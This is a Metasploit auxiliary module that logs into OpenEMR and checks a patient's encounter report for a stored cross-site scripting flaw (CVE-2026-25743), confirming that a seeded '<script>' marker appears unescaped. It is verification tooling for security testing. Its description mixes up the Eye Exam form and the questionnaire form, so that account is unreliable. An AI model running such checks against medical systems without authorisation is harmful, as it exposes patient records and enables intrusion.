##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 7.0.4.1 Questionnaire Assessments Report Stored XSS',
        'Description' => %q{
          Stored XSS (CWE-79) in the OpenEMR Eye Exam (eye_mag) form prior to 7.0.4.1. The questionnaire form's
          report renderer interface/forms/questionnaire_assessments/report.php echoes QuestionnaireResponseService::buildQuestionnaireResponseHtml of the stored FHIR answer
          (extractAnswerValue returns valueString/valueCoding display raw into a span, no escaping). The questionnaire answers are
          operator/clinician-entered and persisted across the form_eye_* tables, then rendered into
          the patient's encounter summary through interface/patient_file/report/custom_report.php,
          so a payload stored in an answer value executes in the browser of any
          staff member who views that patient's report. This module authenticates, binds the session
          to the target patient, renders the custom report for the target encounter, and confirms the
          stored payload is reflected verbatim (unescaped) into the HTML. Read-only: it only reads a
          pre-seeded throwaway questionnaire fixture.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25743']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID', [true, 'Patient id the seeded eye-exam fixture belongs to', 1002]),
        OptString.new('FORMKEY', [true, 'custom_report form key formdir_formid (e.g. questionnaire_assessments_992001)', '']),
        OptInt.new('ENCOUNTER', [true, 'Encounter id of the seeded eye-exam form', 1]),
        OptString.new('MARKER', [true, 'The stored breakout marker to confirm', '<script>AMNDR25743()</script>'])
      ]
    )
  end

  def run
    cookie = do_login
    return if cookie.nil?

    # bind the session to the patient (globals.php sets $pid from session)
    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
      'cookie' => cookie,
      'vars_get' => { 'set_pid' => datastore['PID'].to_s, 'site' => datastore['SITE'] }
    )

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'report', 'custom_report.php'),
      'cookie' => cookie,
      'vars_post' => { datastore['FORMKEY'] => datastore['ENCOUNTER'].to_s }
    )
    unless res
      print_error('No response from custom_report.php')
      return
    end

    body = res.body.to_s
    marker = datastore['MARKER']
    raw = body.include?(marker)
    encoded = body.include?(marker.gsub('<', '&lt;').gsub('>', '&gt;')) && !raw

    print_status("POST custom_report.php (pid=#{datastore['PID']}, #{datastore['FORMKEY']}=#{datastore['ENCOUNTER']}) -> HTTP #{res.code}, len=#{body.length}")
    print_status("stored answer payload reflected verbatim (unescaped)=#{raw}")

    if raw
      print_good('CVE-2026-25743 confirmed - the stored questionnaire answer is echoed raw into the ' \
                 'encounter report (no htmlspecialchars). Stored XSS in the patient summary.')
      if (i = body.index(marker))
        print_line(body[[i - 40, 0].max, 100])
      end
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'questionnaire_assessments report buildQuestionnaireResponseHtml stored XSS')
    else
      print_error("Not confirmed (marker not reflected raw#{encoded ? ' - it was entity-encoded (patched)' : ''})")
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
